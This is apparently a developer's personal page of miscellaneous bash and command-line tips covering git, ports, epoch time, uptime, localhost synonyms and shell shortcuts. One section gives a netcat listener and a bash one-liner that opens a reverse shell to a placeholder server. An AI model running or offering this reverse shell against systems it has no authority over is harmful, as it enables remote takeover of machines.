## bash
As a Linux developer you need a strong command line game. `bash` is ubiquitous, and a powerful language in itself without resorting to something like Python.

{List of top ten Linux command line commands}

### git
`git` is super powerful on the command line and pretty much essential. Use it to managed your chores.

See [how to undo almost anything with git](https://github.blog/2015-06-08-how-to-undo-almost-anything-with-git/).

### Send a string to an IP/port
```bash
telnet 127.0.0.1 80

(echo hello; sleep 1) | telnet 127.0.0.1 80

echo hello > /dev/tcp/127.0.0.1/80

echo hello | nc localhost 80
```

### Reverse shell
```bash
# server
nc -knvlp 3389

# client
bash -i >& /dev/tcp/server_ip/3389 0>&1
```

### Target everything but one file
```
git add !(unit.md)
```

### Print a random line from a file
```bash
shuf -n 1 readme.txt
```

### Print epoch seconds
From bash 5.

```bash
echo $EPOCHREALTIME
1614870873.574544

echo $EPOCHSECONDS
1614870876
```

### uptime
The three load average values are 1, 5 and 15 minutes.

```bash
uptime
15:29:28 up 20:23, 0 users, load average: 5.08, 1.49, 0.51
```

### stress
Stress your system in different ways.

```bash
stress --cpu 8
```

### Print number of processors
```
make -j $(nproc)
```

### Synonyms for localhost

```bash
localhost
127.0.0.1
127.0.0.2
127.0.0.3
127.1
0.0.0.0
0 # wut
```

### Move a file out of the way
```bash
mv {,_}.bash_history
```

### pushd equivalent
I use this all the time. Rather than `pushd` and `popd` to navigate around the file system:
```bash
# Navigate to new dir
cd ~/deanturpin.gitlab.io/content/post

# Return whence you came
cd -
```

### Last argument
I've used `esc shift -` to get the last argument from the previous command for a long time. But it's a little unweildy and you can do the same with `alt .`.

